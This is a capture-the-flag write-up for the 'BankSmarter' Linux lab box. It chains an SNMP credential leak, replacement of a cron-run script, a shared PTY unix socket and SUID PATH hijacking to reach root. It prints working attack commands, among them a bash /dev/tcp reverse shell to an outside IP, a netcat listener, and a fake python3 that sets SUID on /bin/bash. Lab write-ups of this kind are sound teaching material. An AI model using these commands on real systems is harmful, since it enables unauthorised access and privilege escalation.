---
title: "BankSmarter"
subtitle: "SNMP leaks a credential, cron runs a script we can replace, a unix socket hands out ronnie's shell, and an SUID wrapper falls to PATH"
date: 2027-01-01T02:00:00+01:00
weight: 1
platform: "HackSmarter"
os: "Linux"
difficulty: "Medium"
techniques: ["SNMP", "cron", "Unix socket", "SUID", "PATH hijacking"]
summary: "BankSmarter is a medium Linux box on HackSmarter. We start with an SNMP credential leak, move to scott.weiland through a cron script replacement, then ronnie.stone through a unix socket, and end at root via SUID PATH hijacking."
tags: ["hacksmarter", "linux", "snmp", "privesc"]
---

BankSmarter is a medium-rated Linux machine on HackSmarter. You are a senior operator on a
red team engagement against a standalone bank server: initial access, escalate to root,
read the flag in `/root`. All you get is an IP. No CVEs here; what we find is a chain of
small permission mistakes across three accounts.

## Recon

### Nmap (TCP scan)

```bash
$ nmap -A -p- -T4 10.1.188.58
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
```

- Only SSH is open on TCP. Nothing else to aim at, so we change layer: let us scan UDP and
  see what shows up.

### Nmap (UDP scan)

```bash
$ nmap -sU -p 161 10.1.188.58
PORT    STATE SERVICE
161/udp open  snmp
```

- Port 161 is open: an SNMP agent listening on the box. SNMP is worth a look because it is
  frequently left with the default community string.

### SNMP (Port 161)

```bash
$ snmpwalk -c public -v1 10.1.188.58
iso.3.6.1.2.1.1.1.0 = STRING: "Linux ip-10-1-188-58 6.14.0-1012-aws #12~24.04.1-Ubuntu SMP Fri Aug 15 00:16:05 UTC 2025 x86_64"
iso.3.6.1.2.1.1.2.0 = OID: iso.3.6.1.4.1.8072.3.2.10
iso.3.6.1.2.1.1.3.0 = Timeticks: (24416) 0:04:04.16
iso.3.6.1.2.1.1.4.0 = STRING: "\"Admin Layne.Stanley:5t6^jahTRjab\""
iso.3.6.1.2.1.1.5.0 = STRING: "ip-10-1-188-58"
iso.3.6.1.2.1.1.6.0 = STRING: "\"Indianapolis\""
```

![snmpwalk output with the sysContact line highlighted](img-1.png "The SNMP sysContact field holds a name and a password instead of an email address")

- The `public` community works, and `sysContact` (1.1.4.0) does not hold an email address:
  it holds `Admin Layne.Stanley:5t6^jahTRjab`.
- Looks like a display name and a password. We try it on SSH as `layne.stanley`, the
  lowercase form of that name. (The box answered on a different address the next session,
  which is what you see below; same machine.)

## Shell as layne.stanley

### SSH with the SNMP credential

```bash
$ ssh layne.stanley@10.1.253.123
layne.stanley@10.1.253.123's password: 5t6^jahTRjab
```

![ssh layne.stanley@10.1.253.123](img-2.png "Password authentication accepts the credential found over SNMP")

- The password works. First shell on the box: `layne.stanley`. The prompt is a plain
  `-bash-5.2$`, an account with no rc files.
- We have `read` and `execute` on a backup script that sits in layne's home directory but
  is not owned by layne. Let's look around.

## Shell as scott.weiland

A backup script lives in the home directory. We do not own it, but layne's home is layne's
to write in. Before touching anything we run pspy to see what the box does on its own:

```text
2026/11/20 00:33:01 CMD: UID=1002  PID=1536   | /bin/sh -c bash  /home/layne.stanley/bankSmarter_backup.sh
2026/11/20 00:33:01 CMD: UID=1002  PID=1537   |
2026/11/20 00:33:01 CMD: UID=1002  PID=1538   |
2026/11/20 00:33:01 CMD: UID=1002  PID=1539   |
```

![pspy showing the cron job and its uid](img-3.png "pspy: the backup script runs every minute as UID 1002")

### The cron script

- The script is executed by cron every minute as UID 1002. `id scott.weiland` tells who
  that is, and what groups the account carries:

```text
uid=1002(scott.weiland) gid=1002(scott.weiland) groups=1002(scott.weiland),1003(ronnie.stone),1005(tmuxshare),1006(tmuxusers),1007(tmuxshared),1008(bank-team)
```

![id scott.weiland](img-4.png "id scott.weiland: member of ronnie.stone and bank-team")

- We cannot edit the script in place (it is scott's), but on Linux deleting a file depends
  on the permissions of the directory, not of the file. layne owns the directory, so
  `rm -rf` works and we drop a replacement with the same name. Give it executable
  permission and wait for cron:

```bash
$ rm -rf bankSmarter_backup.sh
$ echo "bash -i >& /dev/tcp/10.200.123.120/9001 0>&1" > bankSmarter_backup.sh
$ chmod +x bankSmarter_backup.sh
```

![rm and echo of the fake backup script](img-5.png "Deleting the original script and writing the reverse shell under the same name")

- With a listener up we wait one minute:

```text
$ nc -lvnp 9001
listening on [any] 9001 ...
connect to [10.200.123.120] from (UNKNOWN) [10.1.253.123] 39046
bash: cannot set terminal process group (1084): Inappropriate ioctl for device
bash: no job control in this shell
bash-5.2$ whoami
scott.weiland
```

![netcat captures the reverse shell, whoami scott.weiland](img-6.png "The listener catches the cron shell: whoami returns scott.weiland")

- We get a shell as `scott.weiland` in a raw socket, so there is no job control and no tty
  (the two bash warnings). That is fine for enumeration.

## Shell as ronnie.stone

scott is in `bank-team`, and that group can reach `/opt/bank`. pspy again:

```text
2026/11/20 16:55:10 CMD: UID=1003  PID=529    | /usr/bin/python3 /opt/bank/pty_server.py
```

![pspy showing pty_server.py as UID 1003](img-7.png "pspy: pty_server.py runs as UID 1003, which is ronnie.stone")

### pty_server.py and the live socket

- UID 1003 is `ronnie.stone`, the other user from the group list. The script:

```text
bash-5.2$ cd /opt/bank/
bash-5.2$ ls -la
total 24
drwxr-x--- 4 root      bank-team      4096 Sep 12  2025 .
drwxr-xr-x 3 root      root           4096 Sep 12  2025 ..
drwxr-xr-x 2 root      root           4096 Sep 12  2025 logs
-rwxr-x--- 1 ronnie.stone bank-team      1369 Sep 12  2025 pty_server.py
drwxrws--- 2 ronnie.stone bank-team    4096 Nov 20 16:47 sockets
-rwxr-xr-x 1 ronnie.stone ronnie.stone  1668 Sep 12  2025 start_ronnie_tmux.sh
bash-5.2$ cat pty_server.py
#!/usr/bin/env python3

import os, pty, socket, select, pwd, grp

SOCKET = "/opt/bank/sockets/live.sock"
```

![ls of /opt/bank and the head of pty_server.py](img-8.png "/opt/bank listing and the socket path defined in pty_server.py")

- `pty_server.py` imports `pty`, `socket`, `select`, `pwd` and `grp`: it opens a
  pseudo-terminal and serves it over a unix socket at `/opt/bank/sockets/live.sock`. Any
  user who can connect gets the shell of the user running the server, which is
  `ronnie.stone`.
- `sockets` is `drwxrws---` on `bank-team`. We are in `bank-team` as scott, so we can reach
  the socket. `ss -lnx` confirms it is listening:

```text
Netid State  Recv-Q Send-Q Local Address:Port                Peer Address:Port
u_str LISTEN 0      5      /opt/bank/sockets/live.sock 5927   * 0
```

![ss -lnx, live.sock highlighted](img-9.png "ss -lnx: live.sock listening in /opt/bank/sockets")

- socat is on the box; connect and we are ronnie:

```bash
$ socat - UNIX-CONNECT:/opt/bank/sockets/live.sock
bash-5.2$ whoami
ronnie.stone
```

![socat connect, whoami ronnie.stone](img-10.png "socat to the socket: whoami returns ronnie.stone")

## Shell as root

With ronnie we look for anything the box gives us. SUID binaries:

```bash
$ find / -perm -4000 2>/dev/null
/usr/local/bin/bank_backupd
...
```

![find SUID listing, bank_backupd highlighted](img-11.png "find -perm -4000 highlights a custom SUID binary in /usr/local/bin")

### bank_backupd

- `bank_backupd` is not a distribution binary. Next to it, in the same folder:

```text
$ cd /usr/local/bin && ls -la
-rwxr-xr-x 1 root root      330 Sep 12  2025 bank_backup.py
-rwsr-x--- 1 root bankers 16192 Sep 12  2025 bank_backupd
```

![ls -la /usr/local/bin](img-12.png "bank_backupd is SUID root and executable only by group bankers")

- `bank_backupd` is SUID root and executable only by group `bankers`, which ronnie is in.
  The Python file next to it is world readable:

```python
#!/usr/bin/env python3

import hashlib, time, os

print("[bank_backup.py] Running internal Python verification...")

time.sleep(1)

print("[bank_backup.py] Hashing account transactions...")

# Fake hash calculation

print(hashlib.sha256(b"transaction data").hexdigest())

print("[bank_backup.py] Backup completed successfully.")
```

![cat bank_backup.py](img-13.png "bank_backup.py: a fake hash and a PATH-resolved shebang")

- The whole script is a fake hash over a constant. The line that matters is the first one:
  `#!/usr/bin/env python3`. The wrapper calls that script; `strings` shows `setuid`,
  `setgid`, `execv`, `/bin/env`, `python3`, `/usr/local/bin/bank_backup.py`, `exec failed`.

```text
$ strings bank_backupd
...
setgid
setuid
...
execv
...
/bin/env
python3
/usr/local/bin/bank_backup.py
exec failed
```

![strings bank_backupd](img-14.png "strings: the wrapper execs /usr/local/bin/bank_backup.py through /bin/env python3")

- The kernel hands the shebang to `/usr/bin/env`, and `env` looks for `python3` in `PATH`.
  `PATH` is ours. We create a fake `python3` in a directory we can write to that makes bash
  SUID, give it execution permission and put that directory first in `PATH`:

```bash
$ echo "chmod 4775 /bin/bash" > python3
$ chmod +x python3
$ export PATH=.:$PATH
$ echo $PATH
.:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/snap/bin
```

![echo chmod into a fake python3](img-15.png "A fake python3 in the working directory that sets the SUID bit on bash")
![export PATH and echo $PATH](img-16.png "PATH now starts with a dot, so env resolves python3 to our file")

- Run the SUID wrapper. With `.` first, `env python3` finds our file and runs it with the
  wrapper's effective uid (root). The script puts the SUID bit on `/bin/bash`:

```text
$ /usr/local/bin/bank_backupd
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1446024 Mar 31  2024 /bin/bash
```

![run bank_backupd and ls -la /bin/bash](img-17.png "After bank_backupd runs, /bin/bash is SUID root")

- `bash -p` keeps the effective user id instead of dropping it when real and effective uid
  differ:

```text
bash-5.2$ bash -p
bash-5.2# whoami
root
```

![bash -p then whoami root](img-18.png "bash -p keeps the effective uid: whoami returns root")

- That is root. The flag in `/root` is readable.

## Final Thoughts

No exploit code, no CVEs: four misconfigurations stacked on top of each other, and each one
only makes sense after the previous account's privileges. SNMP left with `public` and a
login in `sysContact`. A cron job that runs a script from a home directory the owning user
can write to (delete depends on the directory, not on the file). A unix socket that serves
a PTY to everyone in the group, no check of who connects. And an SUID wrapper whose
shebang resolves `python3` through `PATH`. `#!/usr/bin/python3` in that script would have
ended the chain right there.